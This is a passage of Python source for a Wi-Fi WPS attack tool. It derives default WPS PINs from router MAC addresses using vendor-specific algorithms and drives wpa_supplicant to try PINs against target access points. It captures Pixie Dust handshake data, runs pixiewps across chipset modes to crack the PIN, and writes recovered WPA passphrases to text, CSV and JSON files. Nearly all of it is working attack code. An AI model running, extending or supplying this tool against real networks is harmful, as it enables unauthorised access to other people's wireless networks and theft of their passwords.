        b = [int(x, 16) for x in mac.string.split(':')]
        xored = (b[0] ^ b[3]) << 16 | (b[1] ^ b[4]) << 8 | (b[2] ^ b[5])
        return (xored * 0x25 + (b[5] ^ b[2])) % 10000000

    def pinBSS(self, mac):
        """BSS/MediaLink/Rosewill devices -- reverse-XOR of NIC bytes."""
        nic = mac.integer & 0xFFFFFF
        b0 = (nic >> 16) & 0xFF
        b1 = (nic >>  8) & 0xFF
        b2 =  nic        & 0xFF
        return ((b0 ^ b2) << 16 | (b1 ^ b0) << 8 | (b2 ^ b1)) % 10000000

    def pinAVMFritz(self, mac):
        """AVM FRITZ!Box -- OUI-XOR-NIC with nibble rotation."""
        oui = (mac.integer >> 24) & 0xFFFFFF
        nic =  mac.integer        & 0xFFFFFF
        return (oui ^ nic ^ ((nic << 4 | nic >> 20) & 0xFFFFFF)) % 10000000

    def pinBuffalo(self, mac):
        """Buffalo WHR/LS/FS series -- NIC byte-pair XOR shuffle."""
        nic = mac.integer & 0xFFFFFF
        b0 = (nic >> 16) & 0xFF
        b1 = (nic >>  8) & 0xFF
        b2 =  nic        & 0xFF
        return ((b2 ^ b0) << 16 | (b0 ^ b1) << 8 | (b1 ^ b2)) % 10000000

    def pinAlcatel(self, mac):
        """Alcatel-Lucent I-240W/Nokia (ISP ONT) -- reversed-NIC XOR OUI scaled."""
        b = [int(x, 16) for x in mac.string.split(':')]
        rev_nic = b[5] | (b[4] << 8) | (b[3] << 16)
        oui_xor = (b[0] << 16) | (b[1] << 8) | b[2]
        return ((rev_nic ^ oui_xor) * 0x3D) % 10000000

    def pinTechnicolor(self, mac):
        """Technicolor TG582n/TG589/TG799 -- NIC x prime + OUI nibble."""
        nic = mac.integer & 0xFFFFFF
        oui_lo = (mac.integer >> 24) & 0xFF
        return (nic * 0x0B + oui_lo * 0x100) % 10000000

    def pinMercusys(self, mac):
        """Mercusys (TP-Link sub-brand) -- XOR fold + prime multiply."""
        b = [int(x, 16) for x in mac.string.split(':')]
        v = ((b[0] ^ b[3]) << 16) | ((b[1] ^ b[4]) << 8) | (b[2] ^ b[5])
        return (v * 0x1D + (b[5] ^ b[0])) % 10000000

    def pinRuijie(self, mac):
        """Ruijie/Reyee (Chinese ISP gear) -- OUI-fold NIC XOR."""
        oui = (mac.integer >> 24) & 0xFFFFFF
        nic = mac.integer & 0xFFFFFF
        fold = ((oui & 0xFF) << 16) | ((oui >> 8 & 0xFF) << 8) | (oui >> 16 & 0xFF)
        return (fold ^ nic ^ 0xA5A5A5) % 10000000

    def pinGLiNet(self, mac):
        """GL.iNet travel router -- byte-sum + nibble-XOR."""
        b = [int(x, 16) for x in mac.string.split(':')]
        s = sum(b)
        return ((s ^ (b[5] << 8 | b[4])) * 0x13 + b[0]) % 10000000

    # -- Universal Arcadyan/Vodafone DSL engine ---------------------------------
    @staticmethod
    def _algo_dsl_mac_sn(mac_int, sn='', init=None):
        if init is None:
            init = {}
        if not sn:
            sn = ''
        sn = sn.zfill(4) if len(sn) < 4 else sn[-4:]
        sn_nibbles = []
        for c in sn:
            try:
                sn_nibbles.append(int(c, 16))
            except ValueError:
                sn_nibbles.append(0)
        nic = [
            (mac_int & 0xFFFF) >> 12,
            (mac_int & 0xFFF) >> 8,
            (mac_int & 0xFF) >> 4,
            mac_int & 0xF,
        ]
        bk1      = init.get('bk1', 60)
        bk2      = init.get('bk2', 195)
        k1_init  = init.get('k1', 0)
        k2_init  = init.get('k2', 0)
        pin_init = init.get('pin', 0)
        xor_init = init.get('xor', 0)
        sub_mode = init.get('sub', 0)
        sk       = init.get('sk', 0)
        skv      = init.get('skv', 0)
        bx       = init.get('bx', [])
        k1, i = k1_init & 0xF, 0
        bk1c = bk1
        while bk1c:
            if bk1c & 1:
                k1 += nic[i] if i < 4 else sn_nibbles[i - 4]
                k1 &= 0xF
            bk1c >>= 1
            i += 1
        k2, i = k2_init & 0xF, 0
        bk2c = bk2
        while bk2c:
            if bk2c & 1:
                k2 += nic[i] if i < 4 else sn_nibbles[i - 4]
                k2 &= 0xF
            bk2c >>= 1
            i += 1
        pin = pin_init
        for bx_val in bx:
            xor, i, bx_copy = xor_init & 0xF, 0, bx_val
            while bx_copy:
                if bx_copy & 1:
                    if i > 4:
                        xor ^= sn_nibbles[i - 4]
                    elif i > 1:
                        xor ^= nic[i - 1]
                    elif i > 0:
                        xor ^= k2
                    else:
                        xor ^= k1
                bx_copy >>= 1
                i += 1
            pin = (pin << 4) | xor
        if sub_mode == 1:
            mult = k2 if sk > 1 else (k1 if sk > 0 else skv)
            return (pin % 10000000) - ((pin // 10000000) * mult)
        elif sub_mode == 2:
            mult = k2 if sk > 1 else (k1 if sk > 0 else skv)
            return (pin % 10000000) + ((pin // 10000000) * mult)
        return pin % 10000000

    def pinBelkin(self, mac, sn=''):
        return self._algo_dsl_mac_sn(mac.integer, sn, {'bx': [66, 129, 209, 10, 24, 3, 39]})

    def pinEasyBoxDSL(self, mac, sn=''):
        if not sn:
            sn = str(mac.integer & 0xFFFF)
        return self._algo_dsl_mac_sn(mac.integer, sn, {'bx': [129, 65, 6, 10, 136, 80, 33]})

    def pinLivebox(self, mac, sn=''):
        return self._algo_dsl_mac_sn(mac.integer - 2, sn, {'bx': [129, 65, 6, 10, 136, 80, 33]})


# -- Helpers ---------------------------------------------------------------------
def recvuntil(pipe, what):
    s = ''
    while True:
        inp = pipe.stdout.read(1)
        if inp == '':
            return s
        s += inp
        if what in s:
            return s


def get_hex(line):
    try:
        a = line.split(':', 3)
        return a[2].replace(' ', '').upper()
    except IndexError:
        return ''


# -- Pixie Dust data container ---------------------------------------------------
class PixiewpsData:
    def __init__(self):
        self.pke      = ''
        self.pkr      = ''
        self.e_hash1  = ''
        self.e_hash2  = ''
        self.authkey  = ''
        self.e_nonce  = ''
        self.r_nonce  = ''
        self.e_s1     = ''
        self.e_s2     = ''

    def clear(self):
        self.__init__()

    def got_all(self):
        return (self.pke and self.pkr and self.e_nonce and self.authkey
                and self.e_hash1 and self.e_hash2)

    def get_pixie_cmd(self, full_range=False, mode=None):
        """Build a pixiewps command string."""
        pixiecmd = ("pixiewps --pke {} --pkr {} --e-hash1 {}"
                    " --e-hash2 {} --authkey {} --e-nonce {}").format(
                    self.pke, self.pkr, self.e_hash1,
                    self.e_hash2, self.authkey, self.e_nonce)
        if self.r_nonce:
            pixiecmd += ' --r-nonce {}'.format(self.r_nonce)
        if self.e_s1:
            pixiecmd += ' --e-s1 {}'.format(self.e_s1)
        if self.e_s2:
            pixiecmd += ' --e-s2 {}'.format(self.e_s2)
        if mode is not None:
            pixiecmd += ' --mode {}'.format(mode)
        if full_range:
            pixiecmd += ' --force'
        return pixiecmd

    def summary(self) -> str:
        """Return a summary of which fields are collected."""
        fields = [
            ('PKE',    bool(self.pke)),
            ('PKR',    bool(self.pkr)),
            ('E-Nonce',bool(self.e_nonce)),
            ('AuthKey',bool(self.authkey)),
            ('E-Hash1',bool(self.e_hash1)),
            ('E-Hash2',bool(self.e_hash2)),
            ('R-Nonce',bool(self.r_nonce)),
            ('E-S1',   bool(self.e_s1)),
            ('E-S2',   bool(self.e_s2)),
        ]
        ok_fields  = [n for n, v in fields if v]
        bad_fields = [n for n, v in fields if not v]
        return (f"  Collected : {', '.join(ok_fields) if ok_fields else 'none'}\n"
                f"  Missing   : {', '.join(bad_fields) if bad_fields else 'none'}")


# -- Connection status tracker ---------------------------------------------------
class ConnectionStatus:
    def __init__(self):
        self.status         = ''
        self.last_m_message = 0
        self.bssid          = ''
        self.essid          = ''
        self.wpa_psk        = ''
        self.wps_locked     = False
        self.lock_wait      = 0

    def isFirstHalfValid(self):
        return self.last_m_message > 5

    def clear(self):
        saved_lock_wait = self.lock_wait
        self.__init__()
        self.lock_wait = saved_lock_wait


# -- Bruteforce progress tracker -------------------------------------------------
class BruteforceStatus:
    def __init__(self):
        self.start_time        = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        self._start_ts         = time.time()
        self.mask              = ''
        self.last_attempt_time = time.time()
        self.attempts_times    = collections.deque(maxlen=15)
        self.counter           = 0
        self.counter_total     = 0
        self.statistics_period = 5

    def display_status(self):
        if not self.attempts_times:
            return
        avg = statistics.mean(self.attempts_times)
        elapsed = time.time() - self._start_ts
        elapsed_str = time.strftime('%H:%M:%S', time.gmtime(int(elapsed)))
        try:
            if len(self.mask) == 4:
                tried = int(self.mask)
            else:
                tried = int(self.mask[:4]) * 1000 + int(self.mask[4:])
        except ValueError:
            tried = 0
        total     = 11000
        pct       = tried / total * 100
        remaining = max(total - tried, 0)
        eta_str   = (time.strftime('%H:%M:%S', time.gmtime(int(remaining * avg)))
                     if avg > 0 and remaining > 0 else '--:--:--')
        bar_len   = 20
        filled    = int(bar_len * tried / total)
        bar       = '#' * filled + '.' * (bar_len - filled)
        print(f'{info} [{bar}] {pct:.1f}% | #{self.counter_total} | PIN {self.mask} | '
              f'elapsed {elapsed_str} | ETA {eta_str} | {avg:.1f}s/pin')

    def registerAttempt(self, mask):
        self.mask = mask
        self.counter += 1
        self.counter_total += 1
        current_time = time.time()
        self.attempts_times.append(current_time - self.last_attempt_time)
        self.last_attempt_time = current_time
        if self.counter == self.statistics_period:
            self.counter = 0
            self.display_status()

    def clear(self):
        self.__init__()


# -- Main application class -------------------------------------------------------
class Companion:
    """Main application class -- wraps wpa_supplicant and orchestrates attacks."""

    def __init__(self, interface, save_result=False, print_debug=False):
        self.interface    = interface
        self.save_result  = save_result
        self.print_debug  = print_debug

        self.tempdir = tempfile.mkdtemp()
        with tempfile.NamedTemporaryFile(mode='w', suffix='.conf', delete=False) as temp:
            temp.write('ctrl_interface={}\nctrl_interface_group=root\nupdate_config=1\n'.format(self.tempdir))
            self.tempconf = temp.name
        self.wpas_ctrl_path = f"{self.tempdir}/{interface}"
        self.__init_wpa_supplicant()

        self.res_socket_file = f"{tempfile._get_default_tempdir()}/{next(tempfile._get_candidate_names())}"
        self.retsock = socket.socket(socket.AF_UNIX, socket.SOCK_DGRAM)
        self.retsock.bind(self.res_socket_file)
        self.retsock.settimeout(10)

        self.pixie_creds      = PixiewpsData()
        self.connection_status = ConnectionStatus()

        user_home = str(pathlib.Path.home())
        self.sessions_dir = f'{user_home}/.FARHAN-Shot/sessions/'
        self.pixiewps_dir = f'{user_home}/.FARHAN-Shot/pixiewps/'
        self.reports_dir  = os.path.dirname(os.path.realpath(__file__)) + '/reports/'
        for d in (self.sessions_dir, self.pixiewps_dir):
            os.makedirs(d, exist_ok=True)

        self.generator      = WPSpin()
        self._current_bssid = ''

        atexit.register(self.cleanup)

    def __init_wpa_supplicant(self):
        # Check wpa_supplicant is available
        if not shutil.which('wpa_supplicant'):
            raise RuntimeError(
                'wpa_supplicant not found. Install with:\n'
                '  apt install wpasupplicant   (Debian/Ubuntu/Kali)\n'
                '  pkg install wpa-supplicant  (Termux)')

        print(f'{info} Starting wpa_supplicant...')
        cmd = 'wpa_supplicant -K -d -Dnl80211,wext,hostapd,wired -i{} -c{}'.format(
            self.interface, self.tempconf)
        self.wpas = subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE,
                                     stderr=subprocess.STDOUT,
                                     encoding='utf-8', errors='replace')
        deadline = time.time() + 30
        while True:
            ret = self.wpas.poll()
            if ret is not None and ret != 0:
                raise ValueError('wpa_supplicant returned an error: ' + self.wpas.communicate()[0])
            if os.path.exists(self.wpas_ctrl_path):
                break
            if time.time() > deadline:
                self.wpas.kill()
                raise ValueError(
                    'wpa_supplicant failed to create control socket within 30 s.\n'
                    'Check that the interface name is correct and that no other '
                    'wpa_supplicant instance is running.\n'
                    'Kill stale instance with: pkill wpa_supplicant')
            time.sleep(.1)

    def sendOnly(self, command):
        self.retsock.sendto(command.encode(), self.wpas_ctrl_path)

    def sendAndReceive(self, command):
        self.retsock.sendto(command.encode(), self.wpas_ctrl_path)
        try:
            (b, address) = self.retsock.recvfrom(4096)
            return b.decode('utf-8', errors='replace')
        except socket.timeout:
            return ''

    @staticmethod
    def _explain_wpas_not_ok_status(command: str, respond: str):
        if command.startswith(('WPS_REG', 'WPS_PBC')):
            if respond == 'UNKNOWN COMMAND':
                return (f'{err} wpa_supplicant compiled without WPS support. '
                        'Rebuild with CONFIG_WPS=y or install a full package.')
        return f'{err} wpa_supplicant returned unexpected response: {respond!r}'

    def __handle_wpas(self, pixiemode=False, pbc_mode=False, verbose=None):
        if not verbose:
            verbose = self.print_debug
        line = self.wpas.stdout.readline()
        if not line:
            self.wpas.wait()
            return False
        line = line.rstrip('\n')

        if verbose:
            sys.stderr.write(line + '\n')

        if line.startswith('WPS: '):
            if 'Building Message M' in line:
                try:
                    raw = line.split('Building Message M')[1].strip()
                    m = re.match(r'(\d+)', raw)
                    n = int(m.group(1)) if m else 0
                    if n:
                        self.connection_status.last_m_message = n
                        print(info + ' Sending WPS Message M{}...'.format(n))
                except (IndexError, ValueError, AttributeError):
                    pass
            elif 'Received M' in line:
                try:
                    raw = line.split('Received M')[1].strip()
                    m = re.match(r'(\d+)', raw)
                    n = int(m.group(1)) if m else 0
                    if n:
                        self.connection_status.last_m_message = n
                        print(info + ' Received WPS Message M{}'.format(n))
                        if n == 5:
                            print(f'{ok} First half of PIN is valid')
                        if pixiemode and n >= 3:
                            print(f'{p_status} Collecting Pixie Dust data (M{n})...')
                except (IndexError, ValueError, AttributeError):
                    pass
            elif 'Received WSC_NACK' in line:
                self.connection_status.status = 'WSC_NACK'
                if pixiemode:
                    print(f'{info} WSC NACK received -- Pixie Dust crypto data captured (expected)')
                else:
                    print(f'{info} Received WSC NACK')
                    print(f'{err} Wrong PIN')
            elif 'Enrollee Nonce' in line and 'hexdump' in line:
                val = get_hex(line)
                if len(val) == 16 * 2:
                    self.pixie_creds.e_nonce = val
                    if pixiemode:
                        print(p_status + ' E-Nonce  : {}'.format(val))
                elif pixiemode:
                    print(f'{warn} E-Nonce parse failed ({len(val)//2 if val else 0}/16 bytes)')
            elif 'DH own Public Key' in line and 'hexdump' in line:
                val = get_hex(line)
                if len(val) == 192 * 2:
                    self.pixie_creds.pkr = val
                    if pixiemode:
                        print(p_status + ' PKR      : {}...'.format(val[:32]))
                elif pixiemode:
                    print(f'{warn} PKR parse failed ({len(val)//2 if val else 0}/192 bytes)')
            elif 'DH peer Public Key' in line and 'hexdump' in line:
                val = get_hex(line)
                if len(val) == 192 * 2:
                    self.pixie_creds.pke = val
                    if pixiemode:
                        print(p_status + ' PKE      : {}...'.format(val[:32]))
                elif pixiemode:
                    print(f'{warn} PKE parse failed ({len(val)//2 if val else 0}/192 bytes)')
            elif 'AuthKey' in line and 'hexdump' in line:
                val = get_hex(line)
                if len(val) == 32 * 2:
                    self.pixie_creds.authkey = val
                    if pixiemode:
                        print(p_status + ' AuthKey  : {}'.format(val))
                elif pixiemode:
                    print(f'{warn} AuthKey parse failed ({len(val)//2 if val else 0}/32 bytes)')
            elif 'E-Hash1' in line and 'hexdump' in line:
                val = get_hex(line)
                if len(val) == 32 * 2:
                    self.pixie_creds.e_hash1 = val
                    if pixiemode:
                        print(p_status + ' E-Hash1  : {}'.format(val))
                elif pixiemode:
                    print(f'{warn} E-Hash1 parse failed ({len(val)//2 if val else 0}/32 bytes)')
            elif 'E-Hash2' in line and 'hexdump' in line:
                val = get_hex(line)
                if len(val) == 32 * 2:
                    self.pixie_creds.e_hash2 = val
                    if pixiemode:
                        print(p_status + ' E-Hash2  : {}'.format(val))
                elif pixiemode:
                    print(f'{warn} E-Hash2 parse failed ({len(val)//2 if val else 0}/32 bytes)')
            elif 'Registrar Nonce' in line and 'hexdump' in line:
                val = get_hex(line)
                if len(val) == 16 * 2:
                    self.pixie_creds.r_nonce = val
                    if pixiemode:
                        print(p_status + ' R-Nonce  : {}'.format(val))
            elif 'E-S1' in line and 'hexdump' in line:
                val = get_hex(line)
                if len(val) == 16 * 2:
                    self.pixie_creds.e_s1 = val
                    if pixiemode:
                        print(p_status + ' E-S1     : {}'.format(val))
            elif 'E-S2' in line and 'hexdump' in line:
                val = get_hex(line)
                if len(val) == 16 * 2:
                    self.pixie_creds.e_s2 = val
                    if pixiemode:
                        print(p_status + ' E-S2     : {}'.format(val))
            elif 'Network Key' in line and 'hexdump' in line:
                self.connection_status.status = 'GOT_PSK'
                try:
                    self.connection_status.wpa_psk = bytes.fromhex(get_hex(line)).decode('utf-8', errors='replace')
                except ValueError:
                    self.connection_status.wpa_psk = ''
        elif ': State: ' in line:
            if '-> SCANNING' in line:
                self.connection_status.status = 'scanning'
                print(f'{info} Scanning...')
        elif 'WPS-AP-SETUP-LOCKED' in line:
            self.connection_status.wps_locked = True
            self.connection_status.status = 'WPS_FAIL'
            wait = self.connection_status.lock_wait or 60
            self.connection_status.lock_wait = min(wait * 2, 600)
            print(f'{warn} WPS is locked on this AP! Backing off for {wait}s...')
            print(f'{info} Tip: try again after lockout expires or use -K Pixie Dust mode')
            for i in range(wait, 0, -5):
                sys.stdout.write(f'\r{warn} Resuming in {i:3d}s...  ')
                sys.stdout.flush()
                time.sleep(5)
            print()
            self.connection_status.wps_locked = False
        elif ('WPS-FAIL' in line) and (self.connection_status.status != ''):
            # Bug fix: don't abort pixiemode before M4 -- we need E-Hash1/E-Hash2
            if not pixiemode or self.connection_status.last_m_message >= 4:
                self.connection_status.status = 'WPS_FAIL'
                print(f'{err} wpa_supplicant WPS-FAIL')
        elif 'Trying to authenticate with' in line:
            self.connection_status.status = 'authenticating'
            if 'SSID' in line:
                try:
                    self.connection_status.essid = codecs.decode(
                        "'".join(line.split("'")[1:-1]),
                        'unicode-escape'
                    ).encode('latin1').decode('utf-8', errors='replace')
                except Exception:
                    self.connection_status.essid = ''
            print(f'{info} Authenticating...')
        elif 'Authentication response' in line:
            print(f'{ok} Authenticated')
        elif 'Trying to associate with' in line:
            self.connection_status.status = 'associating'
            if 'SSID' in line:
                try:
                    self.connection_status.essid = codecs.decode(
                        "'".join(line.split("'")[1:-1]),
                        'unicode-escape'
                    ).encode('latin1').decode('utf-8', errors='replace')
                except Exception:
                    self.connection_status.essid = ''
            print(f'{info} Associating with AP...')
        elif ('Associated with' in line) and (self.interface in line):
            bssid = line.split()[-1].upper()
            if self.connection_status.essid:
                print(ok + ' Associated: {} (ESSID: {})'.format(bssid, self.connection_status.essid))
            else:
                print(ok + ' Associated: {}'.format(bssid))
        elif 'EAPOL: txStart' in line:
            self.connection_status.status = 'eapol_start'
            print(f'{info} EAPOL Start sent...')
        elif 'EAP entering state IDENTITY' in line:
            print(f'{info} Identity Request received')
        elif 'using real identity' in line:
            print(f'{info} Sending Identity Response...')
        elif pbc_mode and ('selected BSS ' in line):
            bssid = line.split('selected BSS ')[-1].split()[0].upper()
            self.connection_status.bssid = bssid
            print(info + ' Selected AP: {}'.format(bssid))

        return True

    def __runPixiewps(self, showcmd=False, full_range=False):
        print(f"\n{info} Running Pixiewps...")
        print(self.pixie_creds.summary())

        def _run_pixiewps(cmd, label='auto'):
            if showcmd or label != 'auto':
                print(f'{info} pixiewps [{label}]:\n    {cmd}')
            r = subprocess.run(cmd, shell=True, stdout=subprocess.PIPE,
                               stderr=subprocess.STDOUT, encoding='utf-8', errors='replace')
            print(r.stdout)
            pin = None
            if r.returncode == 0:
                for ln in r.stdout.splitlines():
                    if '[+]' in ln and 'WPS pin' in ln:
                        p = ln.split(':')[-1].strip()
                        pin = p if p != '<empty>' else "''"
                        break
            sl = r.stdout.lower()
            might = 'might' in sl and 'vulnerable' in sl
            return pin, might

        # Pass 1: auto-detect (no --mode flag)
        cmd = self.pixie_creds.get_pixie_cmd(full_range=full_range)
        pin, might = _run_pixiewps(cmd)
        if pin:
            return pin

        # Pass 2: chipset-specific modes
        _MLABELS = {1: 'Ralink/MediaTek', 2: 'Broadcom', 3: 'Realtek/Ralink-2'}
        chipset_hint = _chipset_mode_hint(self._current_bssid)
        if chipset_hint:
            lbl = _MLABELS[chipset_hint]
            print(f'{info} OUI -> suspected {lbl} chipset -- trying mode {chipset_hint} first')
            _ordered_modes = (
                [(chipset_hint, lbl)] +
                [(m, _MLABELS[m]) for m in (3, 1, 2) if m != chipset_hint]
            )
        else:
            _ordered_modes = [(3, 'Realtek/Ralink-2'), (1, 'Ralink/MediaTek'), (2, 'Broadcom')]

        for mode, label in _ordered_modes:
            print(f'{info} Trying chipset mode {mode} ({label})...')
            cmd_m = self.pixie_creds.get_pixie_cmd(full_range=full_range, mode=mode)
            pin, m2 = _run_pixiewps(cmd_m, label)
            if pin:
                print(f'{ok} Cracked with --mode {mode} ({label})!')
                return pin
            might = might or m2

        # Pass 3: --force retry across all variants
        if might and not full_range:
            print(f'{warn} AP /might be/ vulnerable -- retrying all modes with --force...')
            force_modes = (
                [(None, 'auto+force')] +
                [(m, f'{lbl}+force') for m, lbl in _ordered_modes]
            )
            for mode_opt, label in force_modes:
                cmd_f = self.pixie_creds.get_pixie_cmd(full_range=True, mode=mode_opt)
                pin, _ = _run_pixiewps(cmd_f, label)
                if pin:
                    print(f'{ok} Cracked with {label}!')
                    return pin

        print(f'\n{warn} Pixiewps exhausted all modes without finding the PIN.')
        print(f'{info} This AP may use a strong/non-vulnerable RNG, or the nonce data is stale.')
        print(f'{info} Re-run with -K to collect a fresh WPS handshake and try again.')
        best_cmd = self.pixie_creds.get_pixie_cmd(full_range=True)
        print(f'{info} Manual retry command:\n    {best_cmd}')
        return False

    def __credentialPrint(self, wps_pin=None, wpa_psk=None, essid=None, bssid=None,
                          output_file=None):
        ts = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        print(f"\n{green}{'='*62}{reset}")
        if bssid:
            vendor = _get_vendor(bssid)
            vstr = f' ({vendor})' if vendor else ''
            print(f"{ok} {cyan}AP BSSID :{reset} {white}{bssid}{reset}{vstr}")
        print(f"{ok} {cyan}AP SSID  :{reset} {white}{essid}{reset}")
        print(f"{ok} {cyan}WPS PIN  :{reset} {white}{wps_pin}{reset}")
        print(f"{ok} {cyan}WPA PSK  :{reset} {white}{wpa_psk}{reset}")
        print(f"{ok} {cyan}Time     :{reset} {white}{ts}{reset}")
        print(f"{green}{'='*62}{reset}\n")

        save_entry(ssid=essid, pin=wps_pin, psk=wpa_psk)

        # Write to Wifi.txt in script directory
        try:
            wifi_txt = os.path.join(os.path.dirname(os.path.realpath(__file__)), 'Wifi.txt')
            with open(wifi_txt, 'a', encoding='utf-8') as f:
                f.write('=' * 52 + '\n')
                if bssid:
                    f.write(f' BSSID    : {bssid}\n')
                f.write(f' SSID     : {essid}\n')
                f.write(f' Password : {wpa_psk}\n')
                f.write(f' WPS PIN  : {wps_pin}\n')
                f.write(f' Captured : {ts}\n')
                f.write('=' * 52 + '\n')
            print(f"{ok} Saved to: {wifi_txt}")
        except Exception:
            pass

        # Optional JSON export
        if output_file:
            try:
                records = []
                if os.path.isfile(output_file):
                    with open(output_file, 'r', encoding='utf-8') as jf:
                        try:
                            records = json.load(jf)
                        except json.JSONDecodeError:
                            records = []
                records.append({
                    'bssid': bssid, 'essid': essid,
                    'wps_pin': wps_pin, 'wpa_psk': wpa_psk,
                    'timestamp': ts
                })
                with open(output_file, 'w', encoding='utf-8') as jf:
                    json.dump(records, jf, indent=2, ensure_ascii=False)
                print(f"{ok} JSON export: {output_file}")
            except Exception as e:
                print(f"{warn} Could not write JSON export: {e}")

    def __saveResult(self, bssid, essid, wps_pin, wpa_psk):
        os.makedirs(self.reports_dir, exist_ok=True)
        filename  = self.reports_dir + 'stored'
        dateStr   = datetime.now().strftime("%d.%m.%Y %H:%M")
        vendor    = _get_vendor(bssid) if bssid else ''
        with open(filename + '.txt', 'a', encoding='utf-8') as file:
            file.write('{}\nBSSID: {}{}\nESSID: {}\nWPS PIN: {}\nWPA PSK: {}\n\n'.format(
                dateStr, bssid, f' ({vendor})' if vendor else '', essid, wps_pin, wpa_psk))
        writeTableHeader = not os.path.isfile(filename + '.csv')
        with open(filename + '.csv', 'a', newline='', encoding='utf-8') as file:
            csvWriter = csv.writer(file, delimiter=';', quoting=csv.QUOTE_ALL)
            if writeTableHeader:
                csvWriter.writerow(['Date', 'BSSID', 'Vendor', 'ESSID', 'WPS PIN', 'WPA PSK'])
            csvWriter.writerow([dateStr, bssid, vendor, essid, wps_pin, wpa_psk])
        print(f'{info} Credentials saved: {filename}.txt, {filename}.csv')

    def __savePin(self, bssid, pin):
        filename = self.pixiewps_dir + '{}.run'.format(bssid.replace(':', '').upper())
        with open(filename, 'w') as file:
            file.write(pin)
        print(info + ' PIN saved: {}'.format(filename))

    def __prompt_wpspin(self, bssid):
        """
        Prompt user to select a WPS PIN from the suggested list.
        BUG FIX: always returns a string, not a dict.
        """
        pins = self.generator.getSuggested(bssid)
        if len(pins) > 1:
            print(f'{info} Suggested PINs for {bssid}:')
            print('{:<3} {:<10} {:<}'.format('#', 'PIN', 'Algorithm'))
            for i, pin in enumerate(pins):
                print('{:<3} {:<10} {:<}'.format(
                    f'{i+1})', pin['pin'], pin['name']))
            while True:
                pinNo = input(f'{ask} Select PIN number (or enter PIN directly): ')
                # Allow user to type a raw PIN directly
                if re.match(r'^\d{4,8}$', pinNo.strip()):
                    return pinNo.strip().zfill(8)
                try:
                    idx = int(pinNo)
                    if idx in range(1, len(pins) + 1):
                        return pins[idx - 1]['pin']
                    else:
                        raise IndexError
                except (ValueError, IndexError):
                    print(f'{err} Invalid selection -- enter a number 1-{len(pins)} or a PIN digit string')
        elif len(pins) == 1:
            # BUG FIX: was returning dict, now correctly returns string
            return pins[0]['pin']
        else:
            return '12345670'

    def __wps_connection(self, bssid=None, pin=None, pixiemode=False, pbc_mode=False,
                         verbose=None):
        self.connection_status.clear()
        self.pixie_creds.clear()

        # Drain pending wpa_supplicant output
        while True:
            ready, _, _ = _select.select([self.wpas.stdout], [], [], 0.15)
            if not ready:
                break
            line = self.wpas.stdout.readline()
            if not line:
                break

        if pbc_mode:
            if bssid:
                print(f"{info} WPS push-button connect to {bssid}...")
                cmd = f'WPS_PBC {bssid}'
            else:
                print(f"{info} WPS push-button connect (any AP)...")
                cmd = 'WPS_PBC'
        else:
            print(f"{info} Trying PIN '{pin}'...")
            cmd = f'WPS_REG {bssid} {pin}'

        r = self.sendAndReceive(cmd)
        if 'OK' not in r:
            self.connection_status.status = 'WPS_FAIL'
            print(self._explain_wpas_not_ok_status(cmd, r))
            return False

        # Use timeout from global args if available
        conn_timeout = getattr(globals().get('args'), 'timeout', 30) or 30
        deadline = time.time() + conn_timeout

        while True:
            if time.time() > deadline:
                print(f'{warn} WPS exchange timed out after {conn_timeout}s -- '
                      f'AP may be unreachable or rate-limiting.')
                self.connection_status.status = 'WPS_FAIL'
                break
            ready, _, _ = _select.select([self.wpas.stdout], [], [], 1.0)
            if not ready:
                continue
            res = self.__handle_wpas(pixiemode=pixiemode, pbc_mode=pbc_mode, verbose=verbose)
            if not res:
                break
            if self.connection_status.status in ('WSC_NACK', 'GOT_PSK', 'WPS_FAIL'):
                break

        self.sendOnly('WPS_CANCEL')
        return False

    def single_connection(self, bssid=None, ssid=None, pin=None, pixiemode=False,
                          pbc_mode=False, showpixiecmd=False, pixieforce=False,
                          store_pin_on_fail=False, output_file=None):
        if not pin:
            if pixiemode:
                try:
                    filename = self.pixiewps_dir + '{}.run'.format(
                        bssid.replace(':', '').upper())
                    with open(filename, 'r') as file:
                        t_pin = file.readline().strip()
                        if input(f'[?] Use previously calculated PIN {t_pin}? [n/Y] ').lower() != 'n':
                            pin = t_pin
                        else:
                            raise FileNotFoundError
                except FileNotFoundError:
                    pin = self.generator.getLikely(bssid) or '12345670'
            elif not pbc_mode:
                pin = self.__prompt_wpspin(bssid) or '12345670'

        self._current_bssid = bssid or ''

        if bssid and not pbc_mode:
            vendor = _get_vendor(bssid)
            vstr = f' [{vendor}]' if vendor else ''
            print(f'{info} Target: {bssid}{vstr}')
            if ssid:
                print(f'{info} SSID  : {ssid}')

        if pixiemode and not pbc_mode:
            pxps_ver = _check_pixiewps()
            if pxps_ver is None:
                print(f'{err} pixiewps not found!')
                print(f'{info} Install: apt install pixiewps  |  pkg install pixiewps (Termux)')
                return False
            print(f'{info} Using: {pxps_ver}')

        if pbc_mode:
            self.__wps_connection(bssid, pbc_mode=pbc_mode)
            bssid = self.connection_status.bssid
            pin   = '<PBC mode>'
        elif store_pin_on_fail:
            try:
                self.__wps_connection(bssid, pin, pixiemode)
            except KeyboardInterrupt:
                print("\nAborting...")
                self.__savePin(bssid, pin)
                return False
        else:
            self.__wps_connection(bssid, pin, pixiemode)

        if self.connection_status.status == 'GOT_PSK':
            self.__credentialPrint(pin, self.connection_status.wpa_psk,
                                   self.connection_status.essid, bssid=bssid,
                                   output_file=output_file)
            if self.save_result:
                self.__saveResult(bssid, self.connection_status.essid,
                                  pin, self.connection_status.wpa_psk)
            if not pbc_mode:
                filename = self.pixiewps_dir + '{}.run'.format(bssid.replace(':', '').upper())
                try:
                    os.remove(filename)
                except FileNotFoundError:
                    pass
            return True

        elif pixiemode:
            if self.pixie_creds.got_all():
                pixiedust_pin = self.__runPixiewps(showpixiecmd, pixieforce)
                if pixiedust_pin:
                    return self.single_connection(bssid, pin=pixiedust_pin, pixiemode=False,
                                                  store_pin_on_fail=True, output_file=output_file)
                print(f'{warn} Pixie Dust failed -- AP may not be vulnerable or nonce expired.')
                print(f'{info} Re-run with -K to collect a fresh handshake.')
                return False
            else:
                missing = []
                if not self.pixie_creds.pke:     missing.append('PKE')
                if not self.pixie_creds.pkr:     missing.append('PKR')
                if not self.pixie_creds.e_nonce: missing.append('E-Nonce')
                if not self.pixie_creds.authkey: missing.append('AuthKey')
                if not self.pixie_creds.e_hash1: missing.append('E-Hash1')
                if not self.pixie_creds.e_hash2: missing.append('E-Hash2')
                last_m = self.connection_status.last_m_message
